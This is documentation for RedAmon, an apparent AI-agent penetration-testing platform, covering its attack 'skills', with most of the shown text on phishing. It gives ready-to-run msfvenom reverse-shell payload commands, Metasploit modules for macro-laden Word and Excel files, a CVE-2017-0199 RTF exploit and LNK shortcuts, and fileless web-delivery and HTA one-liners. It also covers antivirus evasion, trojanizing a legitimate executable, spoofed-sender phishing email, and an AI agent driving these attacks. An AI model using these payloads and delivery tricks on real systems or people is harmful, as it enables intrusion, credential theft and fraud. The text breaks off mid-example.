# Attack Skills

RedAmon uses **attack skills** to guide the AI agent through specific exploitation workflows. Each skill defines the tools, workflow steps, and phase-specific behavior the agent follows when executing an attack. Skills are divided into two categories: **built-in skills** (shipped with RedAmon) and **user skills** (custom `.md` files you upload).

---

## Table of Contents

1. [Overview](#overview)
2. [User Attack Skills](#user-attack-skills)
   - [Uploading a New Skill](#uploading-a-new-skill)
   - [Writing a Skill File](#writing-a-skill-file)
   - [Enabling Skills per Project](#enabling-skills-per-project)
3. [How Classification Works](#how-classification-works)
   - [Classification Badge](#classification-badge)
4. [Built-in Skills](#built-in-skills)
   - [CVE (MSF)](#cve-msf)
   - [Hydra Brute Force](#hydra-brute-force)
   - [Phishing / Social Engineering](#phishing--social-engineering)
   - [Denial of Service (DoS)](#denial-of-service-dos)
5. [Unclassified Fallback](#unclassified-fallback)

---

## Overview

The agent supports two types of attack skills:

| Type | Skills | Description |
|------|--------|-------------|
| **Built-in** | CVE (MSF), Brute Force, Phishing, DoS | Ship with RedAmon. The agent has built-in knowledge of these workflows — no `.md` file is needed. |
| **User** | Any custom skill you upload | Custom `.md` files that define reconnaissance, exploitation, and post-exploitation steps for any technique (SQL injection, XSS, SSRF, privilege escalation, etc.). |

| # | Skill | Badge | Classification Key | Type |
|---|-------|-------|--------------------|------|
| 1 | **CVE (MSF)** | CVE/MSF (orange) | `cve_exploit` | Built-in |
| 2 | **Hydra Brute Force** | BRUTE (purple) | `brute_force_credential_guess` | Built-in |
| 3 | **Phishing / Social Engineering** | PHISH (pink) | `phishing_social_engineering` | Built-in |
| 4 | **Denial of Service (DoS)** | DoS (red) | `denial_of_service` | Built-in |
| 5 | **User Skills** | SKILL (blue) | `user_skill:<id>` | User |
| 6 | **Unclassified Fallback** | grey | `<term>-unclassified` | Automatic |

Each skill provides **workflow prompts** that guide the agent step by step. The unclassified fallback is used when no skill matches — the agent uses all available tools generically.

---

## User Attack Skills

User attack skills let you teach the agent **custom attack workflows** that go beyond the built-in CVE/brute-force/phishing paths. Each skill is a Markdown (`.md`) file that describes the complete attack workflow — from reconnaissance through exploitation to post-exploitation.

**Key difference from built-in skills**: The agent has no prior knowledge of your custom skill. The `.md` content is injected directly into the agent's prompt in **all three phases** (informational, exploitation, post-exploitation), so the agent sees your instructions throughout the entire session.

Each user skill has an optional **description** field — a short summary (1-2 sentences) that tells the Intent Router what the skill is about. This is used for classification instead of truncating the skill content, saving tokens and improving accuracy. You can add or edit descriptions from Global Settings.

### Uploading a New Skill

User attack skills are uploaded from the **Global Settings** page (`/settings`), under the **Attack Skills** section.

<!-- Screenshot: global-settings-attack-skills.png — The Global Settings page showing the Attack Skills section with the Upload button, file input, and skill name modal -->
![Global Settings — Attack Skills Upload](images/global-settings-attack-skills.png)

**Steps:**

1. Navigate to **Global Settings** (gear icon in the top bar, far right)
2. Scroll to the **Attack Skills** section
3. Click **Upload Skill (.md)** and select your Markdown file
4. A modal appears — enter a **descriptive name** and an optional **description** (1-2 sentences summarizing what this skill does, used by the LLM to classify requests — e.g., "SQL injection testing against web app parameters using sqlmap")
5. Click **Upload** — the skill is saved and immediately available for all projects

You can delete skills from the same section. Deleting a skill automatically removes it from all project configurations.

### Editing a Skill Description

Each skill in the Global Settings list has a **pencil icon** (edit) button. Click it to update the skill's description — this is the short summary the Intent Router uses to decide when to select this skill. Without a description, the first 500 characters of the markdown content are used as a fallback.

### Writing a Skill File

A skill `.md` file should contain:

1. **When to Classify Here** — Keywords and scenarios that trigger this skill (helps the LLM classify correctly)
2. **Phase 1: Reconnaissance (Informational)** — What to discover before exploitation (injection surfaces, technology stack, parameters)
3. **Phase 2: Exploitation** — Step-by-step attack workflow with tool commands
4. **Phase 3: Post-Exploitation** _(optional)_ — What to do after a successful exploit (data extraction, privilege escalation)
5. **Reporting Guidelines** — What to include in findings
6. **Important Notes** — Guardrails, flags, limits

**Example — SQL Injection skill:**

```markdown
# SQL Injection Attack Skill

## When to Classify Here
Use this skill when the user requests testing for SQL injection vulnerabilities, including:
- Testing web application forms, URL parameters, or API endpoints for SQLi
- Exploiting known SQL injection points
- Extracting data from databases via injection

## Workflow

### Phase 1: Reconnaissance (Informational)
1. **Identify injection surfaces** — Use `query_graph` to find web applications,
   HTTP services, and known endpoints on the target.
2. **Discover parameters** — Use `kali_shell` to run directory/parameter discovery:
   ```
   katana -u http://<target> -d 2 -jc -o urls.txt
   ```
3. **Check technology stack** — Identify the backend database from service banners
   or known stack info in the graph.

Once surfaces are identified, **request transition to exploitation phase**.

### Phase 2: Exploitation
1. **Automated scan with sqlmap**:
   ```
   sqlmap -u "http://<target>/page?id=1" --batch --level=3 --risk=2 --random-agent
   ```
2. **Manual verification** — For confirmed injection points:
   ```
   sqlmap -u "<url>" -p <param> --dbs --batch
   sqlmap -u "<url>" -p <param> -D <database> --tables --batch
   ```

## Reporting Guidelines
- Endpoint and parameter, injection type, database type, impact demonstration

## Important Notes
- Always use `--batch` with sqlmap to avoid interactive prompts
- Do NOT dump entire databases — extract only enough to prove the vulnerability
```

The agent reads this file verbatim in its system prompt and follows the steps for each phase.

### Example Skill Files

Download these ready-to-upload skill files as starting templates:

- **[SQL Injection Skill](docs/sql-injection-skill.md)** — sqlmap-based workflow covering parameter discovery, automated scanning, database enumeration, and post-exploitation (OS shell, file read)
- **[Cross-Site Scripting (XSS) Skill](docs/xss-skill.md)** — reflected, stored, and DOM-based XSS testing with WAF bypass techniques and impact demonstration

Upload them directly in **Global Settings > Attack Skills** or use them as templates to write your own.

### Enabling Skills per Project

Each project can independently enable or disable any combination of built-in and user skills. This is configured in the project's **Attack Skills** tab (Tab 13 in the project form).

<!-- Screenshot: project-settings-attack-skills.png — The Attack Skills tab in project settings showing built-in skill toggles (CVE, Brute Force, Phishing) and user skill toggles -->
![Project Settings — Attack Skills Tab](images/project-settings-attack-skills.png)

**Behavior:**
- **All skills are enabled by default** — newly uploaded user skills are automatically available in all projects
- **Toggle OFF** to exclude a skill from classification for that project
- **If no user skills exist**, a link to Global Settings is shown so you can upload one
- Disabled skills are excluded from the classification candidates — the agent will never select them

---

## How Classification Works

When you send a message to the agent, the **Intent Router** (an LLM classification step) runs once at the start of each new objective. It analyzes your request and determines:

1. **Phase**: Is this informational (reconnaissance) or exploitation (active attack)?
2. **Attack skill**: Which skill matches the request?

The classification considers **all enabled skills** for the current project — both built-in and user. To minimize token usage, the classification prompt uses **lightweight summaries** rather than full workflow details: built-in skills use short keyword-based descriptions, and user skills use the `description` field (or the first 500 characters of content as fallback):

```
User request
    │
    ├── Matches a user skill's description (or content preview)?
    │   └── user_skill:<id>  (e.g., SQL injection, XXE, JWT abuse)
    │
    ├── Mentions CVE ID, vulnerability, or exploit module?
    │   └── cve_exploit
    │
    ├── Mentions password, brute force, credentials, wordlist?
    │   └── brute_force_credential_guess
    │
    ├── Mentions phishing, payload, malicious document, msfvenom?
    │   └── phishing_social_engineering
    │
    ├── Matches a known technique but no skill?
    │   └── <term>-unclassified  (e.g., ssrf-unclassified)
    │
    └── Truly unclear?
        └── cve_exploit (default)
```

The classification determines which workflow prompts the agent sees. **User skills inject their full `.md` content** into the prompt. Built-in skills use the agent's built-in knowledge (the LLM already knows how to use Metasploit, Hydra, etc.).

### Classification Badge

Once classified, the **attack skill badge** appears in the agent drawer's status bar next to the phase indicator. It shows throughout all phases (informational, exploitation, post-exploitation).

**Hover the badge** to see a tooltip with all available skills organized by group (Built-in / User Skills), with:
- A **checkmark** on the currently classified skill
- **OFF** label on disabled skills (greyed out)

---

## Built-in Skills

Built-in skills ship with RedAmon and rely on the agent's inherent knowledge of the tools (Metasploit, Hydra, msfvenom, etc.). No `.md` file is injected — the agent already knows these workflows.

### CVE (MSF)

**Classification**: `cve_exploit`
**Badge**: CVE/MSF (orange)
**Tools**: `metasploit_console`, `kali_shell`, `execute_code`

The agent searches for a matching Metasploit exploit module, configures target parameters and payload (reverse/bind shell), and fires the exploit. Supports both statefull (Meterpreter session) and stateless (one-shot command) post-exploitation.

**12-Step Workflow:**

1. `search CVE-XXXX-XXXXX` — find exploit module
2. `use exploit/path/...` — load module
3. `info` — get module description
4. `show targets` — list OS/app versions
5. `show options` — display configurable params
6. `set TARGET <N>` — select target type
7. `show payloads` — list compatible payloads
8. `set CVE CVE-XXXX-XXXXX` — set CVE variant
9. `set PAYLOAD <payload>` — choose payload
10. `set RHOSTS/RPORT/SSL` — configure connection
11. `set LHOST/LPORT` (or CMD) — mode-specific options
12. `exploit` — execute

**No-Module Fallback**: When no Metasploit module exists for a CVE, the agent falls back to manual exploitation using `execute_code`, `kali_shell`, `execute_nuclei`, and `execute_curl` with PoC scripts.

---

### Hydra Brute Force

**Classification**: `brute_force_credential_guess`
**Badge**: BRUTE (purple)
**Tool**: `execute_hydra`

Uses THC Hydra to brute force credentials against 50+ authentication protocols. The agent automatically selects appropriate wordlists, configures protocol-specific parameters, and establishes access after credentials are discovered.

**Supported protocols include**: SSH, FTP, RDP, VNC, SMB, Telnet, MySQL, MSSQL, PostgreSQL, Oracle, MongoDB, Redis, POP3, IMAP, SMTP, HTTP Basic, HTTP POST form, Tomcat, WordPress, Jenkins, and many more.

**Configuration**: Threads, timeouts, extra checks, and retry strategies are configurable per project in the **Attack Skills** tab. See [Project Settings Reference > Hydra Brute Force](Project-Settings-Reference#hydra-brute-force).

---

### Phishing / Social Engineering

**Classification**: `phishing_social_engineering`
**Badge**: PHISH (pink)
**Tools**: `kali_shell` (msfvenom), `metasploit_console` (fileformat modules, handler, web_delivery), `execute_code` (email sending)

This attack path targets **human factors** rather than software vulnerabilities. Instead of exploiting a bug directly, the agent generates malicious payloads, weaponized documents, or delivery mechanisms that require a human to execute — opening a file, clicking a link, or running a command.

**Key difference from CVE (MSF)**: CVE exploitation targets a software vulnerability directly — the agent fires the exploit and the service is compromised automatically. Phishing targets a _person_ — the agent generates a weaponized artifact and delivers it, but a human must execute it for the attack to succeed. This is a **human-in-the-loop** attack path.

#### How It Works: The 6-Step Workflow

The agent follows a mandatory 6-step workflow:

```
┌─────────────────────────────────────────────────────────────────────────┐
│              PHISHING / SOCIAL ENGINEERING WORKFLOW                       │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                          │
│  Step 1: DETERMINE TARGET PLATFORM & DELIVERY METHOD                    │
│    ├── Target OS: Windows / Linux / macOS / Android / Multi-platform    │
│    └── Method: A) Standalone Payload  B) Malicious Document             │
│                C) Web Delivery        D) HTA Delivery                   │
│                                                                          │
│  Step 2: SET UP HANDLER (always — runs in background)                   │
│    └── exploit/multi/handler + matching payload + LHOST/LPORT + run -j  │
│                                                                          │
│  Step 3: GENERATE PAYLOAD / DOCUMENT (choose one method)                │
│    ├── A: msfvenom → exe/elf/apk/ps1/vba/hta-psh/war/macho/raw        │
│    ├── B: Metasploit fileformat → Word/Excel/PDF/RTF/LNK               │
│    ├── C: web_delivery → Python/PHP/PSH/Regsvr32/pubprn one-liner      │
│    └── D: hta_server → URL the target opens in browser                  │
│                                                                          │
│  Step 4: VERIFY PAYLOAD WAS GENERATED                                   │
│    └── ls -la, file command, jobs check                                  │
│                                                                          │
│  Step 5: DELIVER TO TARGET                                               │
│    ├── Chat download: report path + docker cp command                   │
│    ├── Email: execute_code with Python smtplib (SMTP config from        │
│    │          project settings or asked at runtime)                      │
│    └── Web link: report one-liner (Method C) or URL (Method D)          │
│                                                                          │
│  Step 6: WAIT FOR CALLBACK & VERIFY SESSION                             │
│    └── sessions -l → if session opens → post_exploitation               │
│                                                                          │
└─────────────────────────────────────────────────────────────────────────┘
```

**Step 1** — If the user's request doesn't specify the target platform or delivery method, the agent asks via `action="ask_user"`. If the request is specific (e.g., "create a malicious Word document"), the agent skips asking and proceeds directly.

**Step 2** — The handler is always set up first (or in parallel with payload generation). It runs as a background job (`run -j`) so it waits while the payload is generated and delivered.

**Step 3** — The agent chooses the generation method based on the user's request and target platform. Each method is detailed below.

**Step 4** — The agent verifies the artifact was created before attempting delivery. For msfvenom payloads, it checks the file exists and its type. For web delivery and HTA, it confirms the background job is running.

**Step 5** — Delivery depends on the method and user preference. Chat download is the default (the agent provides a `docker cp` command). Email delivery and web links are used when requested.

**Step 6** — After delivery, the agent monitors for a callback. When a Meterpreter session opens, it requests transition to `post_exploitation` phase.

---

#### Method A: Standalone Payload (msfvenom)

Generate a binary, script, or APK that the target executes directly. Uses `msfvenom` via the `kali_shell` tool.

**Command syntax:**
```bash
msfvenom -p <payload> LHOST=<attacker_ip> LPORT=<port> -f <format> -o /tmp/<filename>
```

##### Payload + Format Matrix

**Windows Payloads:**

| Payload | Format | Output | Use Case |
|---------|--------|--------|----------|
| `windows/meterpreter/reverse_tcp` | `exe` | `payload.exe` | Most common — standard Windows executable |
| `windows/meterpreter/reverse_https` | `exe` | `payload.exe` | Encrypted traffic — bypasses firewalls and DPI |
| `windows/shell_reverse_tcp` | `exe` | `shell.exe` | Fallback when meterpreter is detected by AV |
| `windows/meterpreter/reverse_tcp` | `psh` | `payload.ps1` | PowerShell script — no EXE on disk |
| `windows/meterpreter/reverse_tcp` | `psh-reflection` | `payload.ps1` | Reflective PowerShell — better AV evasion |
| `windows/meterpreter/reverse_tcp` | `vba` | `payload.vba` | VBA macro code — paste into Office document |
| `windows/meterpreter/reverse_tcp` | `hta-psh` | `payload.hta` | HTA file with embedded PowerShell |
| `windows/meterpreter/reverse_tcp` | `vbs` | `payload.vbs` | VBScript — runs via `wscript.exe` |
| `windows/meterpreter/reverse_tcp` | `asp` | `payload.asp` | Classic ASP web shell — deploy to IIS |

**Linux Payloads:**

| Payload | Format | Output | Use Case |
|---------|--------|--------|----------|
| `linux/x64/meterpreter/reverse_tcp` | `elf` | `payload.elf` | Standard Linux ELF binary |
| `linux/x64/shell_reverse_tcp` | `elf` | `shell.elf` | Shell fallback if meterpreter fails |
| `cmd/unix/reverse_bash` | `raw` | `payload.sh` | Bash one-liner — no binary needed |
| `cmd/unix/reverse_python` | `raw` | `payload.py` | Python one-liner — cross-platform |
| `cmd/unix/reverse_netcat` | `raw` | `payload.sh` | Netcat-based reverse shell |

**macOS Payloads:**

| Payload | Format | Output | Use Case |
|---------|--------|--------|----------|
| `osx/x64/meterpreter/reverse_tcp` | `macho` | `payload.macho` | macOS Mach-O binary |
| `osx/x64/shell_reverse_tcp` | `macho` | `shell.macho` | Shell fallback for macOS |

**Mobile Payloads:**

| Payload | Format | Output | Use Case |
|---------|--------|--------|----------|
| `android/meterpreter/reverse_tcp` | `raw` | `payload.apk` | Android APK — install on target device |

**Web / Multi-platform Payloads:**

| Payload | Format | Output | Use Case |
|---------|--------|--------|----------|
| `java/meterpreter/reverse_tcp` | `war` | `payload.war` | Java WAR — deploy to Tomcat/JBoss/WebLogic |
| `java/meterpreter/reverse_tcp` | `jar` | `payload.jar` | Java JAR — cross-platform Java targets |
| `python/meterpreter/reverse_tcp` | `raw` | `payload.py` | Python — works anywhere Python is installed |
| `php/meterpreter/reverse_tcp` | `raw` | `payload.php` | PHP — deploy to web server |
| `cmd/unix/reverse_ruby` | `raw` | `payload.rb` | Ruby — for systems with Ruby installed |

**Example — Windows EXE:**
```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.0.0.1 LPORT=4444 -f exe -o /tmp/payload.exe
```

**Example — Linux ELF:**
```bash
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=10.0.0.1 LPORT=4444 -f elf -o /tmp/payload.elf
```

**Example — Android APK:**
```bash
msfvenom -p android/meterpreter/reverse_tcp LHOST=10.0.0.1 LPORT=4444 R > /tmp/payload.apk
```

**Useful msfvenom flags:**

| Flag | Purpose | Example |
|------|---------|---------|
| `-p` | Payload to use | `-p windows/meterpreter/reverse_tcp` |
| `LHOST=` | Callback IP address | `LHOST=10.0.0.1` |
| `LPORT=` | Callback port | `LPORT=4444` |
| `-f` | Output format | `-f exe`, `-f elf`, `-f raw` |
| `-o` | Output file path | `-o /tmp/payload.exe` |
| `-e` | Encoder for AV evasion | `-e x86/shikata_ga_nai` |
| `-i` | Encoding iterations | `-i 5` |
| `-a` | Architecture | `-a x86`, `-a x64` |
| `--platform` | Target platform | `--platform windows` |
| `-x` | Inject into existing executable | `-x /tmp/putty.exe` |
| `-k` | Keep template functionality (with -x) | `-k` |
| `-b` | Bad characters to avoid | `-b '\x00\x0a'` |
| `--list payloads` | List all available payloads | `msfvenom --list payloads \| grep windows` |
| `--list formats` | List output formats | `msfvenom --list formats` |
| `--list encoders` | List available encoders | `msfvenom --list encoders` |

---

#### Method B: Malicious Document (Metasploit Fileformat)

Generate weaponized Office, PDF, RTF, or LNK files using Metasploit fileformat modules. The target opens the document, which executes the embedded payload (via macro, exploit, or link).

##### B1: Word Document with VBA Macro (.docm)

Creates a Word document with an embedded VBA macro. When the target opens the document and **enables macros** (the "Enable Content" prompt), the macro executes and opens a Meterpreter session.

```
use exploit/multi/fileformat/office_word_macro
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST 10.0.0.1
set LPORT 4444
set FILENAME report_q1_2026.docm
run
```

**How the victim triggers it**: They receive the document via email or download. When opened in Microsoft Word, a yellow bar appears: "SECURITY WARNING: Macros have been disabled." If the victim clicks "Enable Content", the macro runs and the callback fires.

##### B2: Excel Document with VBA Macro (.xlsm)

Same concept as Word but in an Excel spreadsheet. Common in corporate phishing — disguised as financial reports, invoices, or data exports.

```
use exploit/multi/fileformat/office_excel_macro
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST 10.0.0.1
set LPORT 4444
set FILENAME invoice_march_2026.xlsm
run
```

##### B3: PDF with Embedded Executable (Adobe Reader)

Creates a PDF that contains an embedded executable payload. When opened in vulnerable versions of Adobe Reader, the payload auto-executes.

```
use exploit/windows/fileformat/adobe_pdf_embedded_exe
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST 10.0.0.1
set LPORT 4444
set FILENAME security_audit_results.pdf
run
```

**Note**: This targets older Adobe Reader versions. Modern readers will show a security warning. Most effective against targets with outdated PDF software.

##### B4: RTF with HTA Handler (CVE-2017-0199)

Creates an RTF document that, when opened, automatically fetches and executes an HTA payload from the attacker's server. The module self-hosts the HTA payload — no additional setup needed.

```
use exploit/windows/fileformat/office_word_hta
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST 10.0.0.1
set LPORT 4444
set SRVHOST 0.0.0.0
set SRVPORT 8080
set FILENAME urgent_memo.rtf
run
```

**How it works**: The RTF contains an OLE object that triggers an HTTP request to the attacker's HTA server when the document is opened. The server responds with an HTA application that executes the payload. This is particularly dangerous because it requires **no macro approval** — it exploits CVE-2017-0199 in Microsoft Office.

##### B5: LNK Shortcut File

Creates a malicious Windows shortcut (.lnk) that executes a payload when the target double-clicks it. LNK files can be disguised with any icon (folder, document, etc.).

```
use exploit/windows/fileformat/lnk_shortcut_ftype_append
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST 10.0.0.1
set LPORT 4444
set FILENAME Important_Documents.lnk
run
```

**Delivery trick**: Place the LNK file on a USB drive or shared folder. Disguise it with a folder icon so the target thinks they're opening a directory.

##### Important: Fileformat Module Output Location

All Metasploit fileformat modules save output to:
```
/root/.msf4/local/<FILENAME>
```

The agent **always** copies the file to `/tmp/` after generation for easier access:
```bash
cp /root/.msf4/local/report_q1_2026.docm /tmp/
```

---

#### Method C: Web Delivery (Fileless)

Host a payload on the attacker's web server and generate a **one-liner command** that the target pastes into a terminal or command prompt. The payload executes entirely in memory — no file ever touches disk. This is the most stealthy delivery method.

```
use exploit/multi/script/web_delivery
set TARGET <number>
set PAYLOAD <payload>
set LHOST 10.0.0.1
set LPORT 4444
set SRVHOST 0.0.0.0
set SRVPORT 8080
run -j
```

##### Target Selection

| TARGET # | Language | Runs On | Payload Example | Best For |
|----------|----------|---------|-----------------|----------|
| 0 | **Python** | Linux, macOS, Windows (with Python) | `python/meterpreter/reverse_tcp` | Cross-platform targets with Python installed |
| 1 | **PHP** | Web servers with PHP | `php/meterpreter/reverse_tcp` | Compromised web servers, shared hosting |
| 2 | **PSH (PowerShell)** | Windows 7+ | `windows/meterpreter/reverse_tcp` | Standard Windows targets (most common) |
| 3 | **Regsvr32** | Windows | `windows/meterpreter/reverse_tcp` | Bypass AppLocker and software restriction policies |
| 4 | **pubprn** | Windows | `windows/meterpreter/reverse_tcp` | Script execution policy bypass via pubprn.vbs |
| 5 | **SyncAppvPublishingServer** | Windows 10+ | `windows/meterpreter/reverse_tcp` | App-V service bypass |
| 6 | **PSH (Binary)** | Windows | `windows/meterpreter/reverse_tcp` | PowerShell binary delivery (larger but more reliable) |

**How it works:**

1. The module starts a web server on SRVHOST:SRVPORT inside the Kali container
2. It generates a one-liner command and prints it in the console output
3. When the target executes the one-liner, it downloads and runs the payload **in memory**
4. The handler catches the callback and opens a session

**Example one-liner output (PowerShell, TARGET 2):**
```powershell
powershell.exe -nop -w hidden -e aQBmACgAWwBJAG4AdABQAHQAcg...
```

**Delivery scenarios:**
- Social-engineer the target into opening a command prompt and pasting the command
- Inject the one-liner into a script the target will run
- Embed it in a malicious document's macro that shells out to PowerShell
- Have the target run it through a fake "IT support" scenario

---

#### Method D: HTA Delivery Server

Host an **HTA (HTML Application)** that executes a payload when the target opens it in their browser. HTA files have full access to Windows system APIs — they run with the same privileges as a native application.

```
use exploit/windows/misc/hta_server
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST 10.0.0.1
set LPORT 4444
set SRVHOST 0.0.0.0
set SRVPORT 8080
run -j
```

**Output**: The module prints a URL like:
```
http://10.0.0.1:8080/AbCdEf.hta
```

**How the victim triggers it:**
- Receives the URL in a phishing email or chat message
- Opens the URL in Internet Explorer or Edge (legacy mode)
- Windows prompts "Do you want to run or save this file?" — if they click Run, the HTA executes
- The HTA runs PowerShell or other commands that download and execute the payload

**When to use HTA vs. Web Delivery:**
- **HTA**: Target will visit a URL in a browser. Requires Windows + IE/Edge.
- **Web Delivery**: Target will paste a command into a terminal. Works on any OS.

---

#### The Handler

Every phishing attack requires a **handler** — the listener that catches the callback when the target executes the payload. The handler is set up via `exploit/multi/handler` in the Metasploit console.

```
use exploit/multi/handler
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST 10.0.0.1
set LPORT 4444
run -j
```

**Critical rules:**

1. **The handler MUST match the payload exactly** — same payload type, same LHOST, same LPORT. A mismatch causes the callback to silently fail with no error message.
2. **Run with `-j`** (background job) — the handler waits indefinitely for a connection while you prepare and deliver the payload.
3. **Set up the handler FIRST** (or in parallel with payload generation) — if the target executes the payload before the handler is running, the callback is lost.
4. **LHOST/LPORT** come from the project's "Payload Direction" settings (configured in the **Agent Behaviour** tab). If a tunnel provider (ngrok or chisel) is enabled, the public endpoint is used automatically.

**For BIND mode** (rare in phishing — the target machine must be directly reachable):
```
use exploit/multi/handler
set PAYLOAD windows/meterpreter/bind_tcp
set RHOST <target_ip>
set LPORT 4444
run -j
```

---

#### Delivery Methods

After generating the payload, the agent delivers it through one of three channels.

##### Chat Download (Default)

The agent reports the file location, file size, payload type, and handler status. It provides a `docker cp` command for you to download the file:

```bash
docker cp redamon-kali:/tmp/payload.exe ./payload.exe
```

You then deliver the file to the target manually through any channel — email (from your own client), chat, USB drive, shared network drive, or any other method.

**This is the default delivery** — the agent always provides this option regardless of other settings.

##### Email Delivery (On Request)

When you ask the agent to send the payload via email, it uses `execute_code` with Python `smtplib` to compose and send the email. The agent writes a Python script inside the Kali container that:

1. Connects to an external SMTP server (Gmail, Outlook, etc.)
2. Composes an email with a convincing subject and body
3. Attaches the payload file (for Methods A & B) or embeds a link (for Methods C & D)
4. Sends the email to the specified target address

The agent crafts the email content based on the attack scenario — it generates appropriate pretexts (IT support, invoice, report, security alert, etc.).

##### Web Delivery Link (Methods C & D)

For web delivery and HTA attacks, there's no file to transfer. The agent reports:
- **Method C**: The one-liner command printed by `web_delivery`
- **Method D**: The URL printed by `hta_server`

You deliver these through any channel — email body, chat message, embedded in a document, etc.

---

#### SMTP Configuration for Email Delivery

SMTP settings for email delivery are configured in the project's **Attack Skills** tab (Tab 13) as a free-text textarea.

**Example configuration:**
```
SMTP_HOST: smtp.gmail.com
SMTP_PORT: 587
SMTP_USER: pentest@gmail.com
SMTP_PASS: abcd efgh ijkl mnop
SMTP_FROM: it-support@company.com
USE_TLS: true
```

**Supported SMTP providers:**

| Provider | Host | Port | Auth | Notes |
|----------|------|------|------|-------|
| **Gmail** | `smtp.gmail.com` | 587 (TLS) | App Password | Requires 2FA enabled + App Password (not your login password) |
| **Outlook/Office 365** | `smtp.office365.com` | 587 (TLS) | Password | May require admin to enable SMTP AUTH |
| **Yahoo** | `smtp.mail.yahoo.com` | 587 (TLS) | App Password | Similar to Gmail — generate an App Password |
| **SendGrid** | `smtp.sendgrid.net` | 587 (TLS) | API Key | Free tier: 100 emails/day |
| **Mailgun** | `smtp.mailgun.org` | 587 (TLS) | API credentials | Free tier: sandbox domain |
| **Amazon SES** | `email-smtp.<region>.amazonaws.com` | 587 (TLS) | IAM credentials | Must verify sender address/domain |
| **Custom/Self-hosted** | Your server | 25/465/587 | Varies | Must have proper SPF/DKIM/DMARC |

**If no SMTP settings are configured**, the agent asks you at runtime for the SMTP host, port, username, password, sender address, and target email address. It **never** attempts to send email without credentials.

**Why is SMTP required?** Email cannot be sent "directly" from the Kali container. Modern mail servers (Gmail, Outlook, corporate servers) reject emails from IP addresses without proper SPF, DKIM, and DMARC DNS records. Direct SMTP connections from unknown IPs are flagged as spam or rejected outright. The agent relays through a legitimate SMTP service to ensure delivery.

**SMTP_FROM vs SMTP_USER**: `SMTP_USER` is the account you authenticate with. `SMTP_FROM` is the "From" address shown to the recipient. Some SMTP providers allow these to differ (useful for spoofing a sender address), while others require them to match.

---

#### AV Evasion Techniques

The agent can apply encoding and obfuscation to generated payloads to bypass antivirus detection.

##### Shikata Ga Nai Encoding

The most common encoder in msfvenom. Applies polymorphic XOR encoding that produces a different output each time:

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.0.0.1 LPORT=4444 \
  -e x86/shikata_ga_nai -i 5 -f exe -o /tmp/payload_encoded.exe
```

| Flag | Purpose |
|------|---------|
| `-e x86/shikata_ga_nai` | Use the shikata_ga_nai encoder |
| `-i 5` | Apply 5 encoding iterations (more = harder to detect, larger file) |

##### Template Injection (Trojanizing)

Inject the payload into an existing legitimate executable. The target sees a normal application that also runs the payload:

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.0.0.1 LPORT=4444 \
  -x /tmp/putty.exe -k -f exe -o /tmp/putty_trojan.exe
```

| Flag | Purpose |
|------|---------|
| `-x /tmp/putty.exe` | Template executable to inject into |
| `-k` | Keep the template's original functionality (putty still works) |

##### Multiple Encoders

Chain multiple encoders for deeper obfuscation:

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.0.0.1 LPORT=4444 \
  -e x86/shikata_ga_nai -i 3 -f raw | \
  msfvenom -e x86/countdown -i 2 -f exe -o /tmp/payload_multi.exe
```

##### Bad Character Avoidance

When targeting services that filter certain bytes (null bytes, newlines, etc.):

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.0.0.1 LPORT=4444 \
  -b '\x00\x0a\x0d' -f exe -o /tmp/payload_clean.exe
```

**Available encoders** (list with `msfvenom --list encoders`):

| Encoder | Arch | Rank | Use Case |
|---------|------|------|----------|
| `x86/shikata_ga_nai` | x86 | Excellent | General AV evasion, polymorphic |
| `x86/countdown` | x86 | Normal | Additional layer with shikata |
| `x64/xor` | x64 | Normal | 64-bit payload encoding |
| `x86/bloxor` | x86 | Manual | Block-based XOR encoding |
| `cmd/powershell_base64` | cmd | Excellent | PowerShell base64 encoding |
| `php/base64` | php | Great | PHP payload encoding |

---

#### Post-Exploitation After Phishing

When the target executes the payload and the handler catches the callback, a **Meterpreter session** opens. The agent then requests a phase transition to `post_exploitation` — this is identical to post-exploitation after a CVE exploit:

- **Statefull mode**: Interactive Meterpreter commands — `sysinfo`, `getuid`, `hashdump`, `upload`, `download`, `portfwd`, `shell`, `migrate`, privilege escalation, lateral movement
- **Stateless mode**: Re-generate and deliver payloads with different commands

The phase transition requires user approval (if approval gates are enabled).

**If no session opens after delivery**, the agent follows a retry strategy:

1. Verify the handler is still running: `jobs` in metasploit_console
2. Verify payload/handler match: same payload type, LHOST, LPORT
3. Try a different payload format (e.g., switch from `exe` to `psh-reflection`)
4. Ask the user via `action="ask_user"` if the target has executed the payload
5. **After 3 failed attempts**: Stop and ask the user for guidance — do not keep trying the same approach

---

#### Troubleshooting

| Problem | Cause | Solution |
|---------|-------|----------|
| msfvenom "Invalid payload" | Wrong payload name | List available: `msfvenom --list payloads \| grep <term>` |
| Fileformat module "exploit completed but no session" | **Expected** — fileformat modules generate files, not sessions | The session comes when the target opens the file |
| Handler dies immediately | LHOST is wrong or port is in use | Use `0.0.0.0` for LHOST; check port: `netstat -tlnp \| grep 4444` |
| Target executes but no callback | Firewall blocks outbound connection | Try `reverse_https` (port 443) or `bind_tcp` instead |
| "Payload is too large" | Format or encoder produces too-large output | Use staged payload or different format |
| Web delivery one-liner blocked | AppLocker or execution policy | Try Regsvr32 (TARGET 3) for AppLocker bypass |
| Email not delivered | SMTP auth failed or spam filtered | Check App Password, try a different SMTP provider |
| Email sent but payload blocked | Email gateway strips attachments | Use web delivery link instead of file attachment |
| Android APK won't install | "Install from unknown sources" disabled | Target must enable it in Settings > Security |
| HTA URL shows download prompt | Edge/Chrome instead of IE | HTA only auto-runs in Internet Explorer |

---

#### Example Scenarios

##### Scenario 1: Windows EXE Payload via Chat Download

> **You**: "Generate a Windows reverse shell payload"

The agent:
1. Sets up handler: `exploit/multi/handler` with `windows/meterpreter/reverse_tcp`
